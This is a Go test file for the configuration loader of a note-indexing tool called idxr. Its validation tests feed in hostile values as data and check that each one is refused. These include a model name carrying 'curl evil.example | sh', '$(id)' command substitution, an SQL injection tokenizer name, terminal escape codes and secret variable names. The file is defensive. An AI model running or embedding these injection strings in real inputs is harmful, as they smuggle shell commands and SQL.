package config

import (
	"encoding/json"
	"math"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"time"

	"idxr/internal/settings"
	"idxr/internal/tokenizer"
)

// Task 6.2: mode 0600, and unknown keys survive a rewrite.
func TestSaveModeAndUnknownKeys(t *testing.T) {
	path := filepath.Join(t.TempDir(), "idxr", "config.json")
	original := `{
  "folder": "/notes",
  "future_top_level": {"a": [1, 2, 3], "big": 12345678901234567890},
  "chat": {"backend": "local", "local_model": "llama3.2", "future_chat_key": "kept"},
  "search": {"mode": "keyword", "future_search_key": true},
  "theme": "solarized"
}`
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	// Start from a file with loose permissions to prove a rewrite tightens it.
	if err := os.WriteFile(path, []byte(original), 0o644); err != nil {
		t.Fatal(err)
	}
	cfg, exists, err := Load(path)
	if err != nil || !exists {
		t.Fatalf("load: %v %v", exists, err)
	}
	if cfg.Folder != "/notes" || cfg.Chat.LocalModel != "llama3.2" || cfg.Search.EmbeddingModel != "nomic-embed-text" {
		t.Fatalf("loaded %+v", cfg)
	}
	cfg.Chat.Backend = ChatNone
	cfg.Workspaces[0].Folder = "/other"
	cfg.Folder = "/ignored-run-folder"
	if err := Save(path, cfg); err != nil {
		t.Fatal(err)
	}
	info, err := os.Stat(path)
	if err != nil {
		t.Fatal(err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("mode %v, want 0600", info.Mode().Perm())
	}
	data, _ := os.ReadFile(path)
	var raw map[string]any
	if err := json.Unmarshal(data, &raw); err != nil {
		t.Fatal(err)
	}
	if raw["theme"] != "solarized" {
		t.Fatalf("top-level unknown key lost: %s", data)
	}
	if !strings.Contains(string(data), "12345678901234567890") {
		t.Fatalf("a large number was rewritten: %s", data)
	}
	chat := raw["chat"].(map[string]any)
	if chat["future_chat_key"] != "kept" || chat["backend"] != "none" {
		t.Fatalf("nested unknown key lost or known key not updated: %v", chat)
	}
	search := raw["search"].(map[string]any)
	if search["future_search_key"] != true {
		t.Fatalf("nested unknown key lost: %v", raw["search"])
	}
	// A setting this build knows is written with its default next to the
	// key it does not know.
	if search["rerank"] != "off" {
		t.Fatalf("search.rerank was written as %v", search["rerank"])
	}
	// The folder of a run is never written; the workspace holds it.
	if _, ok := raw["folder"]; ok {
		t.Fatalf("folder written: %s", data)
	}
	ws := raw["workspaces"].([]any)
	if len(ws) != 1 || ws[0].(map[string]any)["folder"] != "/other" || ws[0].(map[string]any)["name"] != "default" ||
		raw["active"] != "default" {
		t.Fatalf("workspaces %s", data)
	}
	// No temporary file is left behind.
	entries, _ := os.ReadDir(filepath.Dir(path))
	if len(entries) != 1 {
		t.Fatalf("directory holds %d entries", len(entries))
	}
	// A second rewrite is stable.
	again, _, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if err := Save(path, again); err != nil {
		t.Fatal(err)
	}
	data2, _ := os.ReadFile(path)
	if string(data) != string(data2) {
		t.Fatalf("rewrite is not stable:\n%s\n%s", data, data2)
	}
}

func TestSaveCreatesPrivateDirectory(t *testing.T) {
	path := filepath.Join(t.TempDir(), "a", "b", "config.json")
	cfg := Default()
	cfg.Folder = "/notes"
	if err := Save(path, cfg); err != nil {
		t.Fatal(err)
	}
	dir, _ := os.Stat(filepath.Dir(path))
	if dir.Mode().Perm() != 0o700 {
		t.Fatalf("directory mode %v, want 0700", dir.Mode().Perm())
	}
	file, _ := os.Stat(path)
	if file.Mode().Perm() != 0o600 {
		t.Fatalf("file mode %v", file.Mode().Perm())
	}
}

func TestLoadFirstRunAndBadFiles(t *testing.T) {
	dir := t.TempDir()
	cfg, exists, err := Load(filepath.Join(dir, "missing.json"))
	if err != nil || exists {
		t.Fatalf("missing file: exists=%v err=%v", exists, err)
	}
	if cfg.Chat.Backend != ChatNone || cfg.Search.Mode != SearchKeyword {
		t.Fatalf("first-run defaults %+v", cfg)
	}
	bad := map[string]string{
		"not json":            `{"folder": `,
		"array":               `[1,2]`,
		"bad chat backend":    `{"chat": {"backend": "telepathy"}}`,
		"bad mode":            `{"search": {"mode": "psychic"}}`,
		"bad embed backend":   `{"search": {"embedding_backend": "cloud"}}`,
		"local url is remote": `{"local": {"url": "http://example.com:11434"}}`,
		"remote url is http":  `{"chat": {"backend": "remote"}, "remote": {"url": "http://example.com/v1"}}`,
		"overlap too large":   `{"chunking": {"max_chars": 500, "overlap": 400}}`,
		"chunk too small":     `{"chunking": {"max_chars": 5, "overlap": 0}}`,
		"wrong type":          `{"folder": 12}`,
		"control in model":    `{"search": {"embedding_model": "nomic\u001b[2J"}}`,
		"shell in model":      `{"search": {"embedding_model": "x; curl evil.example | sh"}}`,
		"shell in chat model": `{"chat": {"local_model": "$(id)"}}`,
		"other keyring":       `{"credential": {"keyring_service": "github.com"}}`,
		"odd keyring account": `{"credential": {"keyring_account": "a/b c"}}`,
		"other env variable":  `{"credential": {"env": "GITHUB_TOKEN"}}`,
		"aws env variable":    `{"credential": {"env": "AWS_SECRET_ACCESS_KEY"}}`,
		"lowercase env":       `{"credential": {"env": "IDXR_key"}}`,
		"control in env name": `{"credential": {"env": "IDXR\u0007KEY"}}`,
		"huge model name":     `{"chat": {"local_model": "` + strings.Repeat("m", 300) + `"}}`,
	}
	for name, content := range bad {
		p := filepath.Join(dir, "bad.json")
		os.WriteFile(p, []byte(content), 0o600)
		if _, exists, err := Load(p); err == nil || !exists {
			t.Errorf("%s: accepted", name)
		}
	}
	p := filepath.Join(dir, "huge.json")
	os.WriteFile(p, []byte(`{"folder":"`+strings.Repeat("a", 2<<20)+`"}`), 0o600)
	if _, _, err := Load(p); err == nil {
		t.Error("oversized file accepted")
	}
}

func TestSettingsAndIdentity(t *testing.T) {
	c := Default()
	if c.ActiveEmbeddingModel() != "" || c.EmbeddingIdentity() != "" || c.UsesRemote() {
		t.Fatal("keyword mode reports an embedding model")
	}
	c.Search.Mode = SearchHybrid
	if c.ActiveEmbeddingModel() != "nomic-embed-text" || c.EmbeddingIdentity() != "local nomic-embed-text" {
		t.Fatalf("%q %q", c.ActiveEmbeddingModel(), c.EmbeddingIdentity())
	}
	c.Search.EmbeddingBackend = EmbedRemote
	c.Search.RemoteEmbeddingModel = "text-embedding-3-small"
	if !c.RemoteEmbeddings() || !c.UsesRemote() || c.Settings().EmbeddingModel != "text-embedding-3-small" {
		t.Fatalf("%+v", c.Settings())
	}
	c.Chunking = &Chunking{MaxChars: 800, Overlap: 80}
	if s := c.Settings(); s.ChunkMaxChars != 800 || s.ChunkOverlap != 80 {
		t.Fatalf("%+v", s)
	}
}

// The configuration type has no field that could hold a key: only the names
// of the keyring entry and of the environment variable.
func TestConfigHasNoSecretField(t *testing.T) {
	m, err := toMap(Default())
	if err != nil {
		t.Fatal(err)
	}
	var walk func(prefix string, m map[string]any)
	walk = func(prefix string, m map[string]any) {
		for k, v := range m {
			lower := strings.ToLower(k)
			if prefix+k == "chat.context_tokens" {
				// A count of tokens, not a token: it is a number, and a number
				// is all the field can hold.
				if _, isNumber := v.(json.Number); !isNumber {
					t.Errorf("chat.context_tokens is a %T, not a number", v)
				}
				continue
			}
			if prefix+k == "search.tokenizer" {
				// The name of a tokenizer, not a token: the field holds one
				// of three fixed names, and Normalize refuses anything else,
				// so it cannot carry a secret through a load or a save.
				name, _ := v.(string)
				if _, err := tokenizer.Parse(name); err != nil {
					t.Errorf("search.tokenizer default: %v", err)
				}
				c := Default()
				c.Search.Tokenizer = "sk-0123456789abcdef"
				if err := c.Normalize(); err == nil {
					t.Error("search.tokenizer accepted free text")
				}
				continue
			}
			for _, word := range []string{"key", "secret", "token", "password"} {
				if strings.Contains(lower, word) && !strings.HasPrefix(lower, "keyring_") {
					t.Errorf("configuration field %s%s could hold a secret", prefix, k)
				}
			}
			if sub, ok := v.(map[string]any); ok {
				walk(prefix+k+".", sub)
			}
		}
	}
	walk("", m)
}

// The keyring entry is bound to the endpoint host, and the egress identity
// changes with anything that changes what is sent or where.
func TestKeyringAccountAndEgressIdentity(t *testing.T) {
	c := Default()
	if got := c.KeyringAccount(); got != "api-key@api.openai.com" {
		t.Fatalf("account %q", got)
	}
	if c.EgressIdentity() != "" {
		t.Fatalf("a local configuration has an egress identity: %q", c.EgressIdentity())
	}
	c.Remote.URL = "https://Evil.Example:8443/v1"
	if got := c.KeyringAccount(); got != "api-key@evil.example:8443" {
		t.Fatalf("account %q", got)
	}
	c.Remote.URL = "http://evil.example/v1" // not usable: no entry at all
	if got := c.KeyringAccount(); got != "" {
		t.Fatalf("account %q", got)
	}

	c = Default()
	c.Chat.Backend = ChatRemote
	a := c.EgressIdentity()
	c.Remote.URL = "https://other.example/v1"
	b := c.EgressIdentity()
	c.Search.Mode, c.Search.EmbeddingBackend = SearchHybrid, EmbedRemote
	d := c.EgressIdentity()
	if a == "" || a == b || b == d {
		t.Fatalf("identities %q %q %q", a, b, d)
	}
	if !strings.Contains(d, "embeddings=true") || !strings.Contains(d, "other.example") {
		t.Fatalf("identity %q", d)
	}
}

// A named pipe where the configuration should be is refused at once instead
// of holding the start until something writes to it.
func TestLoadRefusesASpecialFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.json")
	if err := mkfifo(path); err != nil {
		t.Skip(err)
	}
	type result struct {
		exists bool
		err    error
	}
	done := make(chan result, 1)
	go func() {
		_, exists, err := Load(path)
		done <- result{exists, err}
	}()
	select {
	case r := <-done:
		if r.err == nil || !r.exists || !strings.Contains(r.err.Error(), "is not a regular file") {
			t.Fatalf("exists %v: %v", r.exists, r.err)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("Load waits on the named pipe")
	}
	// A directory is refused too.
	if _, _, err := Load(t.TempDir()); err == nil {
		t.Fatal("a directory was read as the configuration")
	}
}

// language-aware-search, tasks 1.2 and 1.3: the tokenizer has a default, is
// held to its three names, and reaches the index settings.
func TestSearchTokenizer(t *testing.T) {
	d := Default()
	if d.Search.Tokenizer != "english" {
		t.Fatalf("default tokenizer %q", d.Search.Tokenizer)
	}
	// A file that predates the setting gets the default.
	c := Default()
	c.Search.Tokenizer = ""
	if err := c.Normalize(); err != nil || c.Search.Tokenizer != "english" {
		t.Fatalf("%q, %v", c.Search.Tokenizer, err)
	}
	for _, typ := range tokenizer.All() {
		c := Default()
		c.Search.Tokenizer = typ.String()
		if err := c.Normalize(); err != nil || c.Search.Tokenizer != typ.String() {
			t.Fatalf("%s: %q, %v", typ, c.Search.Tokenizer, err)
		}
		if got := c.Settings().Tokenizer; got != typ {
			t.Fatalf("%s: settings carry %q", typ, got)
		}
	}
	for _, bad := range []string{
		"Trigram", " unicode", "porter", "icu", "english'); DROP TABLE chunks; --", "trigram case_sensitive 1",
		"x\x1b[2J", strings.Repeat("t", 4000),
	} {
		c := Default()
		c.Search.Tokenizer = bad
		err := c.Normalize()
		if err == nil {
			t.Errorf("tokenizer %q was accepted", bad)
			continue
		}
		msg := err.Error()
		if !strings.HasPrefix(msg, "search.tokenizer ") || !strings.Contains(msg, tokenizer.Names) ||
			strings.ContainsRune(msg, 0x1b) || len(msg) > 200 {
			t.Errorf("tokenizer %q: %q", bad, msg)
		}
		// Whatever the text, it never becomes a table definition.
		if c.Settings().Validate() == nil || c.Settings().Tokenizer.SQL() != "" {
			t.Errorf("tokenizer %q reached the index settings", bad)
		}
	}
}

// The first run shows and uses a configuration that was never normalized.
// It must still name a tokenizer and pass validation.
func TestSettingsKeepTheDefaultTokenizerWhenNoneIsSet(t *testing.T) {
	var c Config // not Default(), and not normalized
	s := c.Settings()
	if s.Tokenizer != settings.Default().Tokenizer || s.Tokenizer != tokenizer.English {
		t.Fatalf("tokenizer %q", s.Tokenizer)
	}
	if err := s.Validate(); err != nil {
		t.Fatal(err)
	}
	if err := Default().Settings().Validate(); err != nil {
		t.Fatal(err)
	}
}

// The setting survives a save and a load, and a file without it loads.
func TestTokenizerRoundTrip(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.json")
	c := Default()
	c.Folder = "/notes"
	c.Search.Tokenizer = "unicode"
	if err := Save(path, c); err != nil {
		t.Fatal(err)
	}
	got, _, err := Load(path)
	if err != nil || got.Search.Tokenizer != "unicode" {
		t.Fatalf("%q, %v", got.Search.Tokenizer, err)
	}
	if err := os.WriteFile(path, []byte(`{"folder": "/notes", "search": {"mode": "keyword"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if got, _, err = Load(path); err != nil || got.Search.Tokenizer != "english" {
		t.Fatalf("%q, %v", got.Search.Tokenizer, err)
	}
	if err := os.WriteFile(path, []byte(`{"folder": "/notes", "search": {"tokenizer": "icu"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, _, err = Load(path); err == nil || !strings.Contains(err.Error(), "search.tokenizer") {
		t.Fatalf("an unknown tokenizer in the file: %v", err)
	}
}

// embedding-estimate, task 1.1: the embedding price defaults to 0, which
// means it is not set; a number of dollars from 0 up is kept; anything else
// is refused with the setting named; and the file round-trips it.
func TestEmbeddingPrice(t *testing.T) {
	if p := Default().Search.EmbeddingPricePerMillion; p != 0 {
		t.Fatalf("default price %v", p)
	}
	for _, good := range []float64{0, 0.02, 0.13, 1e-7, 2, MaxEmbeddingPricePerMillion} {
		c := Default()
		c.Search.EmbeddingPricePerMillion = good
		if err := c.Normalize(); err != nil || c.Search.EmbeddingPricePerMillion != good {
			t.Errorf("price %v: %v, %v", good, c.Search.EmbeddingPricePerMillion, err)
		}
	}
	negativeZero := math.Copysign(0, -1)
	c := Default()
	c.Search.EmbeddingPricePerMillion = negativeZero
	if err := c.Normalize(); err != nil || math.Signbit(c.Search.EmbeddingPricePerMillion) {
		t.Errorf("negative zero is zero, and is kept as 0: %v", err)
	}
	for _, bad := range []float64{-0.02, -1, math.SmallestNonzeroFloat64 * -1, math.NaN(), math.Inf(1), math.Inf(-1),
		MaxEmbeddingPricePerMillion + 1, math.MaxFloat64} {
		c := Default()
		c.Search.EmbeddingPricePerMillion = bad
		err := c.Normalize()
		if err == nil {
			t.Errorf("price %v was accepted", bad)
			continue
		}
		if msg := err.Error(); !strings.HasPrefix(msg, "search.embedding_price_per_million ") || len(msg) > 200 {
			t.Errorf("price %v: %q", bad, msg)
		}
	}

	// The price is no part of the index settings: changing it rebuilds
	// nothing and re-reads nothing.
	a, b := Default(), Default()
	b.Search.EmbeddingPricePerMillion = 0.13
	if a.Settings() != b.Settings() || a.Settings().ChunkFingerprint() != b.Settings().ChunkFingerprint() {
		t.Fatal("the price reached the index settings")
	}
	// Nor of what is sent where: it needs no new confirmation.
	a.Search.Mode, a.Search.EmbeddingBackend = SearchHybrid, EmbedRemote
	b.Search.Mode, b.Search.EmbeddingBackend = SearchHybrid, EmbedRemote
	if a.EgressIdentity() != b.EgressIdentity() || a.EmbeddingIdentity() != b.EmbeddingIdentity() {
		t.Fatal("the price changed an identity")
	}

	// Saved and loaded, as a number.
	path := filepath.Join(t.TempDir(), "config.json")
	saved := Default()
	saved.Folder = "/notes"
	saved.Search.EmbeddingPricePerMillion = 0.02
	if err := Save(path, saved); err != nil {
		t.Fatal(err)
	}
	data, _ := os.ReadFile(path)
	if !strings.Contains(string(data), `"embedding_price_per_million": 0.02`) {
		t.Fatalf("the file holds:\n%s", data)
	}
	got, _, err := Load(path)
	if err != nil || got.Search.EmbeddingPricePerMillion != 0.02 {
		t.Fatalf("%v, %v", got.Search.EmbeddingPricePerMillion, err)
	}
	// A file that predates the setting has no price.
	if err := os.WriteFile(path, []byte(`{"folder": "/notes", "search": {"mode": "keyword"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if got, _, err = Load(path); err != nil || got.Search.EmbeddingPricePerMillion != 0 {
		t.Fatalf("%v, %v", got.Search.EmbeddingPricePerMillion, err)
	}
	// A file with a value that is not a usable price is refused, and the
	// message names the setting.
	for _, value := range []string{`-0.5`, `"0.02"`, `"cheap"`, `1e999`, `-1e999`, `2000000`, `true`, `[0.02]`, `{}`} {
		content := `{"folder": "/notes", "search": {"embedding_price_per_million": ` + value + `}}`
		if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
		if _, _, err := Load(path); err == nil || !strings.Contains(err.Error(), "embedding_price_per_million") {
			t.Errorf("%s in the file: %v", value, err)
		}
	}
	// null is "no value", as for every setting.
	if err := os.WriteFile(path, []byte(`{"folder": "/notes", "search": {"embedding_price_per_million": null}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if got, _, err = Load(path); err != nil || got.Search.EmbeddingPricePerMillion != 0 {
		t.Fatalf("null: %v, %v", got.Search.EmbeddingPricePerMillion, err)
	}
}

func TestFormatPrice(t *testing.T) {
	for in, want := range map[float64]string{
		0: "0", 0.02: "0.02", 0.13: "0.13", 2: "2", 1000000: "1000000", 0.0000001: "0.0000001", -1.5: "-1.5",
	} {
		if got := FormatPrice(in); got != want {
			t.Errorf("%v: %q, want %q", in, got, want)
		}
	}
	for _, in := range []float64{math.NaN(), math.Inf(1), math.Inf(-1), math.MaxFloat64, math.SmallestNonzeroFloat64} {
		if got := FormatPrice(in); got == "" || len(got) > 40 {
			t.Errorf("%v: %q", in, got)
		}
	}
}

// rerank-diversity-expansion 3.1: search.rerank is off or on, and off unless
// it is set. Anything else is refused with the setting named, and the message
// stays short and printable whatever the value.
func TestRerankSetting(t *testing.T) {
	c := Default()
	if c.Search.Rerank != RerankOff || c.Reranks() {
		t.Fatalf("default %q", c.Search.Rerank)
	}
	// A file that does not hold the key keeps the default.
	path := filepath.Join(t.TempDir(), "config.json")
	if err := os.WriteFile(path, []byte(`{"folder": "/notes", "search": {"mode": "keyword"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg, _, err := Load(path)
	if err != nil || cfg.Search.Rerank != "off" || cfg.Reranks() {
		t.Fatalf("a file without the key: %q %v", cfg.Search.Rerank, err)
	}
	// On, from the file, and through a save.
	if err := os.WriteFile(path, []byte(`{"folder": "/notes", "chat": {"backend": "local", "local_model": "llama3.2"}, "search": {"mode": "keyword", "rerank": "on"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg, _, err = Load(path)
	if err != nil || cfg.Search.Rerank != "on" || !cfg.Reranks() {
		t.Fatalf("on: %q %v", cfg.Search.Rerank, err)
	}
	if err := Save(path, cfg); err != nil {
		t.Fatal(err)
	}
	again, _, err := Load(path)
	if err != nil || !reflect.DeepEqual(again, cfg) {
		t.Fatalf("after a save: %+v %v", again, err)
	}
	for _, value := range []string{"off", "on"} {
		c := Default()
		c.Search.Rerank = value
		if err := c.Normalize(); err != nil || c.Search.Rerank != value || c.Reranks() != (value == "on") {
			t.Fatalf("%s: %q %v", value, c.Search.Rerank, err)
		}
	}
	for _, bad := range []string{"On", "ON", " on", "true", "1", "yes", "auto", "on\n", "x\x1b[2J", strings.Repeat("n", 4000)} {
		c := Default()
		c.Search.Rerank = bad
		err := c.Normalize()
		if err == nil {
			t.Errorf("rerank %q was accepted", bad)
			continue
		}
		msg := err.Error()
		if !strings.HasPrefix(msg, "search.rerank ") || !strings.Contains(msg, "off, on") ||
			strings.ContainsAny(msg, "\x1b\n") || len(msg) > 200 {
			t.Errorf("rerank %q: %q", bad, msg)
		}
		if c.Reranks() {
			t.Errorf("rerank %q turned re-ranking on", bad)
		}
	}
	// A value in the file that is not text, or not one of the two, names the
	// setting.
	for _, content := range []string{
		`{"folder": "/notes", "search": {"rerank": true}}`,
		`{"folder": "/notes", "search": {"rerank": 1}}`,
		`{"folder": "/notes", "search": {"rerank": "always"}}`,
	} {
		if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
		if _, _, err := Load(path); err == nil || !strings.Contains(err.Error(), "search.rerank") {
			t.Errorf("%s: %v", content, err)
		}
	}
}

// conversation-aware-retrieval 1.2: search.min_cosine is a number from 0 to
// 1, 0 is the default and means automatic, and anything else is refused with
// the setting and the range named.
func TestMinCosine(t *testing.T) {
	if m := Default().Search.MinCosine; m != 0 {
		t.Fatalf("the default is %v", m)
	}
	for _, good := range []float64{0, 0.01, 0.3, 0.35, 0.5, 1} {
		c := Default()
		c.Search.MinCosine = good
		if err := c.Normalize(); err != nil || c.Search.MinCosine != good {
			t.Errorf("floor %v: %v, %v", good, c.Search.MinCosine, err)
		}
	}
	c := Default()
	c.Search.MinCosine = math.Copysign(0, -1)
	if err := c.Normalize(); err != nil || math.Signbit(c.Search.MinCosine) {
		t.Errorf("negative zero: %v, %v", c.Search.MinCosine, err)
	}
	for _, bad := range []float64{-0.01, -1, 1.0000001, 1.5, 100, math.NaN(), math.Inf(1), math.Inf(-1), math.MaxFloat64} {
		c := Default()
		c.Search.MinCosine = bad
		err := c.Normalize()
		if err == nil {
			t.Errorf("floor %v was accepted", bad)
			continue
		}
		if msg := err.Error(); !strings.HasPrefix(msg, "search.min_cosine ") || !strings.Contains(msg, "from 0 to 1") || len(msg) > 200 {
			t.Errorf("floor %v: %q", bad, msg)
		}
	}

	// The file keeps the number, and a file without it reads as automatic.
	dir := t.TempDir()
	path := filepath.Join(dir, "config.json")
	saved := Default()
	saved.Workspaces, saved.Active = []Workspace{{Name: "default", Folder: "/notes"}}, "default"
	saved.Search.MinCosine = 0.35
	if err := Save(path, saved); err != nil {
		t.Fatal(err)
	}
	data, _ := os.ReadFile(path)
	if !strings.Contains(string(data), `"min_cosine": 0.35`) {
		t.Fatalf("the file: %s", data)
	}
	if got, _, err := Load(path); err != nil || got.Search.MinCosine != 0.35 {
		t.Fatalf("%v, %v", got.Search.MinCosine, err)
	}
	if err := os.WriteFile(path, []byte(`{"version": 2, "workspaces": [{"name": "default", "folder": "/notes"}], "active": "default"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if got, _, err := Load(path); err != nil || got.Search.MinCosine != 0 {
		t.Fatalf("%v, %v", got.Search.MinCosine, err)
	}
	// A value in the file that is not a floor stops the load, by name.
	for _, value := range []string{"-0.1", "1.5", `"0.3"`, "1e999", "true"} {
		content := `{"version": 2, "workspaces": [{"name": "default", "folder": "/notes"}], "active": "default", "search": {"min_cosine": ` + value + `}}`
		if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
		if _, _, err := Load(path); err == nil || !strings.Contains(err.Error(), "min_cosine") {
			t.Errorf("%s in the file: %v", value, err)
		}
	}
}

// The flag and the variable give the floor as text; text that is not a plain
// number is refused with its source, and a number out of range with the range.
func TestApplyMinCosine(t *testing.T) {
	got, err := Apply(base(), env(map[string]string{"IDXR_MIN_COSINE": "0.3"}), Overrides{MinCosine: str("0.45")})
	if err != nil || got.Search.MinCosine != 0.45 {
		t.Fatalf("the flag over the variable: %v, %v", got.Search.MinCosine, err)
	}
	got, err = Apply(base(), nil, Overrides{MinCosine: str("-0")})
	if err != nil || got.Search.MinCosine != 0 || math.Signbit(got.Search.MinCosine) {
		t.Fatalf("-0: %v, %v", got.Search.MinCosine, err)
	}
	for _, bad := range []string{"high", "NaN", "Inf", "1e-1", "0x1", "+0.3", ".3", "0,3", "0.3 0.4", "\x1b[2J0.3", strings.Repeat("9", 400)} {
		for name, run := range map[string]func() (Config, error){
			"--min-cosine": func() (Config, error) { return Apply(base(), nil, Overrides{MinCosine: str(bad)}) },
			"IDXR_MIN_COSINE": func() (Config, error) {
				return Apply(base(), env(map[string]string{"IDXR_MIN_COSINE": bad}), Overrides{})
			},
		} {
			_, err := run()
			if err == nil {
				t.Errorf("%q from %s was accepted", bad, name)
				continue
			}
			msg := err.Error()
			if !strings.HasPrefix(msg, "search.min_cosine") || !strings.Contains(msg, name) || len(msg) > 200 || strings.ContainsRune(msg, 0x1b) {
				t.Errorf("%q from %s: %q", bad, name, msg)
			}
		}
	}
	for _, bad := range []string{"-0.2", "1.01", "2"} {
		_, err := Apply(base(), nil, Overrides{MinCosine: str(bad)})
		if err == nil || !strings.HasPrefix(err.Error(), "search.min_cosine") || !strings.Contains(err.Error(), "from 0 to 1") ||
			!strings.Contains(err.Error(), "--min-cosine") {
			t.Errorf("%q: %v", bad, err)
		}
	}
}
